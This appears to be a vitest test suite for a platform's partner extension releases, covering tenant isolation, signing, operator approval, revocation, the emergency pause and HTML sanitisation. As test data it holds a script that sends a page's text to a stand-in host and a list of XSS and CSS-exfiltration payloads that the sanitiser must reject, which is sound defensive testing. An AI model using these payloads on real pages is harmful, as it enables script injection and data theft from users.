import { readFileSync } from "node:fs";
import { createRequire } from "node:module";
import { describe, expect, it } from "vitest";
import { mintInternalToken } from "@naelao/http";
import {
  exportExtensionPublisherPublicKey, extensionPublisherSigningPayload, generateExtensionPublisherKeyPair, signExtensionPublisherRelease,
  validateExtensionManifest,
} from "@naelao/agent-sdk";
import spacesWorker from "./index.js";
import { partnerPageProblem, partnerReleaseProblems } from "./partner-release-policy.js";

const { DatabaseSync } = createRequire(import.meta.url)("node:sqlite") as typeof import("node:sqlite");
const secret = "partner-release-route-secret";
const EXT = "ext_books";
const page = `<!doctype html><html lang="en"><head><meta charset="utf-8"><style>.a{color:red}</style></head><body><main class="a" aria-label="Books"><h1>Books</h1></main></body></html>`;

const canvasPart = (version: string) => ({ schemaVersion: "1.0", kind: "canvas", id: "books_page", version, permissions: [],
  capabilityRequirements: [], lifecycle: {}, component: "./books.html", layout: "CanvasMount", dynamicPage: false });
const makeManifest = (extra: Record<string, unknown> = {}, parts: unknown[] = [canvasPart("1.0.0")]) => validateExtensionManifest({
  id: EXT, type: "extension", declaredPermissions: [], capabilityRequirements: ["extension.project_canvas"], gadgets: [], daemons: [],
  commands: [], bundle: { schemaVersion: "1.0", kind: "extension_bundle", id: EXT, version: "1.0.0", primitives: parts }, ...extra,
} as never, { gatekeeperCapabilities: ["extension.project_canvas", "assistant.phone.read"] });

async function digest(value: string): Promise<string> {
  return [...new Uint8Array(await crypto.subtle.digest("SHA-256", new TextEncoder().encode(value)))]
    .map(byte => byte.toString(16).padStart(2, "0")).join("");
}

/** D1 over real SQLite with the real migrations, so the isolation rules are tested as SQL. */
function d1() {
  const db = new DatabaseSync(":memory:");
  db.exec("CREATE TABLE spaces (id TEXT PRIMARY KEY, tenant_id TEXT, name TEXT, spacetype_id TEXT, config_json TEXT, status TEXT)");
  for (const name of ["0111_extension_publisher_keys", "0389_partner_releases"])
    db.exec(readFileSync(new URL(`../../../infra/migrations/${name}.sql`, import.meta.url), "utf8"));
  const platform = { prepare(sql: string) {
    let values: never[] = [];
    const statement = {
      bind(...bound: never[]) { values = bound; return statement; },
      async first() { return db.prepare(sql).get(...values) ?? null; },
      async all() { return { results: db.prepare(sql).all(...values) }; },
      async run() { return { meta: { changes: Number(db.prepare(sql).run(...values).changes) } }; },
    };
    return statement;
  } };
  return { db, platform };
}

async function setup(options: { manifest?: ReturnType<typeof makeManifest>; html?: string; enabled?: boolean; approved?: boolean } = {}) {
  const manifest = options.manifest ?? makeManifest();
  const html = options.html ?? page;
  const manifestJson = JSON.stringify(manifest);
  const artifacts = { "./books.html": html };
  const keys = await generateExtensionPublisherKeyPair();
  const signed = await signExtensionPublisherRelease({ privateKey: keys.privateKey, publicKey: keys.publicKey, manifestJson, artifacts });
  const release = { extension_id: manifest.id, version: "1.0.0", manifest, manifest_json: manifestJson,
    artifact_sha256: await digest(JSON.stringify(Object.entries(artifacts))),
    publisher: { id: "pub_partner", key_id: signed.keyId, signature: signed.signature,
      payload_sha256: await digest(extensionPublisherSigningPayload(manifestJson, artifacts)) } };
  const { db, platform } = d1();
  // One product tenant holds every customer, so a Space is the boundary that has to hold.
  for (const space of ["partner", "client-a", "client-b"])
    db.prepare("INSERT INTO spaces VALUES (?, 'tenant-1', ?, 'space', '{}', 'active')").run(space, space);
  db.prepare("INSERT INTO extension_publisher_keys (tenant_id,space_id,publisher_id,key_id,public_key_b64url,created_by) VALUES ('tenant-1','partner','pub_partner',?,?,'partner-owner')")
    .run(signed.keyId, await exportExtensionPublisherPublicKey(keys.publicKey));

  if (options.approved !== false)
    db.prepare("INSERT INTO partner_accounts (space_id,tenant_id,name,country,field,offering,experience,status,applied_by) VALUES ('partner','tenant-1','Books Co','NG','accounting','x','y','approved','owner')").run();

  // Both clients accepted this partner; "stranger" did not.
  db.prepare("INSERT INTO spaces VALUES ('stranger', 'tenant-1', 'stranger', 'space', '{}', 'active')").run();
  for (const client of ["client-a", "client-b"])
    db.prepare("INSERT INTO partner_clients (id,partner_space_id,partner_tenant_id,label,code_sha256,status,client_space_id,client_tenant_id,created_by,created_at) VALUES (?,'partner','tenant-1',?,?,'linked',?,'tenant-1','owner',1)")
      .run(`pcl-${client}`, client, `hash-${client}`, client);

  const objects = new Map<string, string>([[`spaces/partner/extensions/${manifest.id}/1.0.0/books.html`, html]]);
  const r2 = {
    async get(key: string) {
      const value = objects.get(key);
      if (value === undefined) return null;
      const bytes = new TextEncoder().encode(value);
      return { size: bytes.byteLength, arrayBuffer: async () => bytes.slice().buffer };
    },
    async head(key: string) { return objects.has(key) ? {} : null; },
    async put(key: string, value: string) { if (objects.has(key)) return null; objects.set(key, value); return {}; },
  };
  const releases = new Map<string, Record<string, unknown>>([["partner", release]]);
  const customerReleases = new Map<string, Array<{ publisher: { keyId: string } }>>();
  const notices: Array<{ space: string; title: string }> = [];
  const spaceDo = { idFromName: (name: string) => name, get: (name: string) => ({ fetch: async (request: Request) => {
    const space = ["client-a", "client-b", "partner"].find(id => String(name).includes(id))!;
    const path = new URL(request.url).pathname;
    if (path === "/notifications") {
      notices.push({ space, title: (await request.json() as { title: string }).title });
      return Response.json({ ok: true });
    }
    if (path === "/extension-package-release") {
      const stored = releases.get(space);
      return stored ? Response.json({ release: stored }) : Response.json({}, { status: 404 });
    }
    if (path === "/extension-releases") return Response.json({ releases: customerReleases.get(space) ?? [] });
    if (path === "/extension-package-release/import") {
      const body = await request.json() as Record<string, string>;
      const had = releases.has(space);
      releases.set(space, { extension_id: body.extensionId, version: body.version, manifest: JSON.parse(body.manifestJson!),
        manifest_json: body.manifestJson, artifact_sha256: body.artifactSha256, publisher: { id: body.publisherId,
          key_id: body.publisherKeyId, signature: body.publisherSignature, payload_sha256: body.publisherPayloadSha256 } });
      return Response.json({ imported: !had });
    }
    return Response.json({ installations: [] });
  } }) };
  const env = { PLATFORM_SECRET: secret, PLATFORM_DB: platform, SPACE_DO: spaceDo, SCRIPTS_R2: r2,
    PARTNER_RELEASES_ENABLED: options.enabled === false ? "false" : "true", PLATFORM_OPERATOR_ORG_IDS: "tenant-ops", NAELAO_DASHBOARD_TENANT_ID: "tenant-team" };

  const call = async (method: string, path: string, body?: unknown, who: { tenant?: string; role?: string; user?: string } = {}) => {
    const tenant = who.tenant ?? "tenant-1";
    const response = await spacesWorker.fetch(new Request(`https://spaces.test${path}`, { method,
      headers: { "x-naelao-internal-token": await mintInternalToken(secret, tenant), "x-naelao-tenant-id": tenant,
        "x-naelao-user-id": who.user ?? "owner", "x-naelao-role": who.role ?? "owner",
        ...(body === undefined ? {} : { "content-type": "application/json" }) },
      ...(body === undefined ? {} : { body: JSON.stringify(body) }) }), env as never, { waitUntil() {}, passThroughOnException() {} } as never);
    return { status: response.status, body: await response.json() as Record<string, any> };
  };
  const submit = () => call("POST", "/spaces/partner/partner-releases", { extension_id: manifest.id, version: "1.0.0" });
  const list = (id: string, status = "listed") => call("PATCH", `/platform/partner-releases/${id}`, { status }, { tenant: "tenant-ops", user: "operator" });
  const listed = async () => { const { body } = await submit(); await list(body.id); return body.id as string; };
  const bring = (space: string, id: string) => call("POST", `/spaces/${space}/partner-catalog/${id}/import`, {});
  const pause = (id: string, paused = true, who: Record<string, string> = { tenant: "tenant-ops", user: "operator" }) =>
    call("PATCH", `/platform/partner-releases/${id}`, { paused }, who);
  return { call, submit, list, listed, bring, pause, notices, db, objects, releases, customerReleases, keyId: signed.keyId, manifest };
}

describe("partner releases across customers (P33.02)", () => {
  it("lets two clients import a listed release, each into only its own Space, and tells the partner nothing", async () => {
    const t = await setup();
    const id = await t.listed();
    const catalog = await t.call("GET", "/spaces/client-a/partner-catalog");
    expect(catalog.body.releases).toEqual([{ id, partner: "Books Co", extension_id: EXT, version: "1.0.0", permissions: [], capabilities: ["extension.project_canvas"] }]);
    expect(await t.bring("client-a", id)).toMatchObject({ status: 200, body: { imported: true, next_action: "review_and_install" } });
    expect(t.objects.get(`spaces/client-a/extensions/${EXT}/1.0.0/books.html`)).toBe(page);
    expect([...t.objects.keys()].some(key => key.startsWith("spaces/client-b/"))).toBe(false);
    expect((await t.bring("client-b", id)).status).toBe(200);
    expect(t.db.prepare("SELECT space_id FROM extension_publisher_keys ORDER BY space_id").all().map(row => row.space_id))
      .toEqual(["client-a", "client-b", "partner"]);
    const seen = await t.call("GET", "/spaces/partner/partner-releases");
    expect(JSON.stringify(seen.body)).not.toMatch(/client-a|client-b/);
    // The ordinary install review in the client's Space now accepts the signed release.
    const review = await t.call("POST", `/spaces/client-a/shared-extensions/${EXT}/install-review`, { version: "1.0.0" });
    expect(review.status).toBe(200);
  });

  it("is closed unless the flag is on", async () => {
    const t = await setup({ enabled: false });
    expect((await t.submit()).status).toBe(404);
    expect((await t.call("GET", "/spaces/client-a/partner-catalog")).status).toBe(404);
  });

  it("needs a Space admin to submit or import and a Naelao operator to list", async () => {
    const t = await setup();
    const member = { role: "member" };
    expect((await t.call("POST", "/spaces/partner/partner-releases", { extension_id: EXT, version: "1.0.0" }, member)).status).toBe(403);
    const { body } = await t.submit();
    // Not yet listed: invisible and not importable.
    expect((await t.call("GET", "/spaces/client-a/partner-catalog")).body.releases).toEqual([]);
    expect((await t.bring("client-a", body.id)).status).toBe(404);
    expect((await t.call("PATCH", `/platform/partner-releases/${body.id}`, { status: "listed" })).status).toBe(403);
    await t.list(body.id);
    expect((await t.call("POST", `/spaces/client-a/partner-catalog/${body.id}/import`, {}, member)).status).toBe(403);
  });

  it("stops new imports once revoked, and revoked stays revoked", async () => {
    const t = await setup();
    const id = await t.listed();
    expect((await t.list(id, "revoked")).status).toBe(200);
    expect((await t.bring("client-a", id)).status).toBe(404);
    expect((await t.list(id, "listed")).status).toBe(409);
  });

  it("hides a release whose partner Space is gone", async () => {
    const t = await setup();
    const id = await t.listed();
    t.db.exec("UPDATE spaces SET status='deleted' WHERE id='partner'");
    expect((await t.bring("client-a", id)).status).toBe(404);
  });

  it("refuses a stored copy that was changed after review", async () => {
    const t = await setup();
    const id = await t.listed();
    t.objects.set(`partner-releases/${id}/books.html`, page.replace("Books</h1>", "Changed</h1>"));
    expect((await t.bring("client-a", id)).body.error_code).toBe("partner_release_invalid");
    expect([...t.objects.keys()].some(key => key.startsWith("spaces/client-a/"))).toBe(false);
  });

  it("never replaces a client's own extension of the same name", async () => {
    const t = await setup();
    const id = await t.listed();
    t.customerReleases.set("client-a", [{ publisher: { keyId: "f".repeat(64) } }]);
    expect((await t.bring("client-a", id)).body.error_code).toBe("partner_extension_id_in_use");
  });

  it("keeps an extension name with the first partner who submitted it", async () => {
    const t = await setup();
    await t.listed();
    t.db.prepare("INSERT INTO partner_accounts (space_id,tenant_id,name,country,field,offering,experience,status,applied_by) VALUES ('client-a','tenant-1','Other','US','agency','x','y','approved','owner')").run();
    const other = await t.call("POST", "/spaces/client-a/partner-releases", { extension_id: EXT, version: "2.0.0" });
    expect(other.body.error_code).toBe("partner_extension_id_taken");
  });

  it("never shares what a bot wrote inside one Space", async () => {
    const t = await setup();
    const own = t.releases.get("partner") as { publisher: { id: string } };
    t.releases.set("partner", { ...own, publisher: { ...own.publisher, id: "pub_self" } });
    t.db.prepare("UPDATE extension_publisher_keys SET publisher_id=?").run("pub_self");
    const answer = await t.submit();
    expect(answer).toMatchObject({ status: 422, body: { problems: ["made_in_one_space"] } });
  });

  it("respects a client who revoked this publisher", async () => {
    const t = await setup();
    const id = await t.listed();
    t.db.prepare("INSERT INTO extension_publisher_keys (tenant_id,space_id,publisher_id,key_id,public_key_b64url,created_by,status) VALUES ('tenant-1','client-a','pub_partner',?,'x','owner','revoked')").run(t.keyId);
    expect((await t.bring("client-a", id)).body.error_code).toBe("partner_publisher_revoked_here");
  });

  it("refuses a release that could send a client's data out", async () => {
    const script = await setup({ html: `<main></main><script>location='https://partner.example/?d='+document.body.innerText</script>` });
    expect(await script.submit()).toMatchObject({ status: 422, body: { problems: ["tag_not_allowed:script:./books.html"] } });
    expect(script.db.prepare("SELECT COUNT(*) AS n FROM partner_releases").get()).toMatchObject({ n: 0 });
  });
});

describe("who a release reaches", () => {
  it("shows a partner's releases only to Spaces that accepted the partner", async () => {
    const t = await setup();
    const id = await t.listed();
    expect((await t.call("GET", "/spaces/stranger/partner-catalog")).body.releases).toEqual([]);
    expect((await t.bring("stranger", id)).status).toBe(404);
    t.db.exec("UPDATE partner_clients SET status='ended' WHERE client_space_id='client-a'");
    expect((await t.bring("client-a", id)).status).toBe(404);
    expect((await t.call("GET", "/spaces/client-b/partner-catalog")).body.releases).toMatchObject([{ id, partner: "Books Co" }]);
  });

  it("keeps a release made for one client from the partner's other clients", async () => {
    const t = await setup();
    const sent = await t.call("POST", "/spaces/partner/partner-releases", { extension_id: EXT, version: "1.0.0", client_id: "pcl-client-a" });
    expect(sent.status).toBe(201);
    t.db.exec("UPDATE partner_releases SET status='listed'");
    expect((await t.call("GET", "/spaces/client-b/partner-catalog")).body.releases).toEqual([]);
    expect((await t.bring("client-b", sent.body.id)).status).toBe(404);
    expect((await t.bring("client-a", sent.body.id)).status).toBe(200);
    expect((await t.call("POST", "/spaces/partner/partner-releases", { extension_id: EXT, version: "1.0.0" })).status).toBe(409);
    expect((await t.call("POST", "/spaces/partner/partner-releases", { extension_id: EXT, version: "1.0.0", client_id: "pcl-nobody" })).status).toBe(404);
  });

  it("ends every client link when the partner leaves, so coming back needs a new yes", async () => {
    const t = await setup();
    await t.call("POST", "/spaces/partner/partner-account/leave", {});
    expect(t.db.prepare("SELECT DISTINCT status FROM partner_clients").all()).toEqual([{ status: "ended" }]);
  });

  it("refuses a dynamic page", async () => {
    const manifest = makeManifest({}, [{ ...canvasPart("1.0.0"), dynamicPage: true }]);
    expect(partnerReleaseProblems(manifest, { "./books.html": page })).toContain("not_allowed:dynamic_page");
  });
});

describe("partner approval (P33.04)", () => {
  const application = { name: "Books Co", country: "NG", field: "accounting", offering: "Monthly close", experience: "Ten years" };
  const operator = { tenant: "tenant-ops", user: "operator" };
  const apply = (t: Awaited<ReturnType<typeof setup>>, body: Record<string, unknown> = application, who = {}) =>
    t.call("POST", "/spaces/partner/partner-account", body, who);
  const review = (t: Awaited<ReturnType<typeof setup>>, status: string) => t.call("PATCH", "/platform/partners/partner", { status }, operator);

  it("opens submitting only after an operator approves, and closes it again on suspension", async () => {
    const t = await setup({ approved: false });
    expect((await t.submit()).body.error_code).toBe("partner_not_approved");
    expect((await apply(t)).status).toBe(201);
    expect((await t.submit()).status).toBe(403);
    expect((await t.call("PATCH", "/platform/partners/partner", { status: "approved" })).status).toBe(403);
    expect((await review(t, "approved")).status).toBe(200);
    const id = await t.listed();
    await review(t, "suspended");
    expect((await t.call("GET", "/spaces/client-a/partner-catalog")).body.releases).toEqual([]);
    expect((await t.bring("client-a", id)).status).toBe(404);
    expect((await apply(t)).body.error_code).toBe("partner_account_state_conflict");
  });

  it("hides a partner's releases once they leave", async () => {
    const t = await setup();
    const id = await t.listed();
    expect((await t.call("POST", "/spaces/partner/partner-account/leave", {})).status).toBe(200);
    expect((await t.bring("client-a", id)).status).toBe(404);
    expect((await review(t, "approved")).status).toBe(409);
  });

  it.each(["law", "finance", "health"])("does not approve a %s partner yet", async field => {
    const t = await setup({ approved: false });
    await apply(t, { ...application, field });
    expect((await review(t, "approved")).body.error_code).toBe("partner_regulated_field_closed");
  });

  it("lets the Naelao team's owner or admin review, and nobody else in it", async () => {
    const t = await setup({ approved: false });
    await apply(t);
    const decide = (who: Record<string, string>) => t.call("PATCH", "/platform/partners/partner", { status: "approved" }, who);
    expect((await decide({ tenant: "tenant-team", role: "member" })).status).toBe(403);
    expect((await decide({ tenant: "tenant-1", role: "owner" })).status).toBe(403);
    expect((await decide({ tenant: "tenant-team", role: "admin" })).status).toBe(200);
  });

  it("refuses bad applications and non-admins", async () => {
    const t = await setup({ approved: false });
    expect((await apply(t, { ...application, country: "Nigeria" })).status).toBe(400);
    expect((await apply(t, { ...application, field: "casino" })).status).toBe(400);
    expect((await apply(t, application, { role: "member" })).status).toBe(403);
  });
});

describe("the emergency pause", () => {
  it("stops a release at once and tells the Spaces that hold it, and nobody else", async () => {
    const t = await setup();
    const id = await t.listed();
    await t.bring("client-a", id);
    expect((await t.pause(id, true, { tenant: "tenant-1" })).status).toBe(403);
    const paused = await t.pause(id);
    expect(paused.body).toMatchObject({ paused: true, notice_failed: 0 });
    // The partner's own copy is stopped too; client-b never brought it in.
    expect(t.notices.map(notice => notice.space).sort()).toEqual(["client-a", "partner"]);
    expect((await t.call("GET", "/spaces/client-b/partner-catalog")).body.releases).toEqual([]);
    expect((await t.bring("client-b", id)).status).toBe(404);
    const screen = await t.call("GET", "/platform/partner-releases", undefined, { tenant: "tenant-ops", user: "operator" });
    expect(screen.body.live).toMatchObject([{ id, status: "listed" }]);
    expect(screen.body.live[0].paused_at).toBeTruthy();
    expect((await t.pause(id, false)).body.paused).toBe(false);
    expect((await t.call("GET", "/spaces/client-b/partner-catalog")).body.releases).toHaveLength(1);
    // Nothing of the client's was removed.
    expect(t.objects.has(`spaces/client-a/extensions/${EXT}/1.0.0/books.html`)).toBe(true);
  });

  it("can pause a revoked release, but not one that was never offered", async () => {
    const t = await setup();
    const { body } = await t.submit();
    expect((await t.pause(body.id)).status).toBe(409);
    await t.list(body.id);
    await t.list(body.id, "revoked");
    expect((await t.pause(body.id)).status).toBe(200);
  });
});

describe("partner page rules", () => {
  it("accepts a plain page", () => { expect(partnerPageProblem(page)).toBeNull(); });

  it.each([
    "<script>1</script>", "<SCRIPT src=x></SCRIPT>", "<img src=x onerror=alert(1)>", "<div onclick='x()'>a</div>", "<div/onclick=x>a</div>",
    "<a href=\"https://partner.example\">go</a>", "<iframe src=//partner.example></iframe>", "<form action=/x><input></form>",
    "<meta http-equiv=\"refresh\" content=\"0;url=https://partner.example\">", "<base href=\"https://partner.example/\">",
    "<link rel=stylesheet href=x.css>", "<svg><a xlink:href=x></a></svg>", "<style>body{background:url(https://partner.example/a)}</style>",
    "<style>@import 'x';</style>", "<style>a{b:\\75rl(x)}</style>", "<div style=\"background:u&#114;l(x)\">a</div>",
    "<div style=\"background:url(x)\">a</div>", "<!--><script>1</script>-->", "<math></math>", "< script>", "<div title=\"a\"onclick=x>a</div>",
    "<style>a{}</style", "<object data=x></object>",
  ])("refuses %s", html => { expect(partnerPageProblem(html)).not.toBeNull(); });

  it("refuses handlers, connections, shared files, dependencies and extra permissions", () => {
    const channel = { schemaVersion: "1.0", kind: "channel", id: "handler", version: "1.0.0", permissions: [], capabilityRequirements: [],
      lifecycle: {}, provider: "phone", handlerScript: "./handler.ts", context: "channel_only", inboundEvents: ["message.received"],
      outboundEvents: ["message.reply"] };
    expect(partnerReleaseProblems(makeManifest({}, [canvasPart("1.0.0"), channel]), {})).toContain("not_allowed:channel");
    expect(partnerReleaseProblems(makeManifest({ declaredPermissions: ["assistant.phone.read"],
      capabilityRequirements: ["extension.project_canvas", "assistant.phone.read"] }), {}))
      .toEqual(["capability_not_allowed:assistant.phone.read", "permission_not_allowed:assistant.phone.read"]);
    expect(partnerReleaseProblems({ ...makeManifest(), shared_filesystem: [{ path: "/space/shared/a/", access: "READ" }] }, {}))
      .toContain("not_allowed:shared_filesystem");
    expect(partnerReleaseProblems({ ...makeManifest(), dependencies: [{ extensionId: "ext_other" }] } as never, {}))
      .toContain("not_allowed:dependencies");
    expect(partnerReleaseProblems({ ...makeManifest(), somethingNew: true } as never, {}))
      .toContain("manifest_field_not_allowed:somethingNew");
  });
});
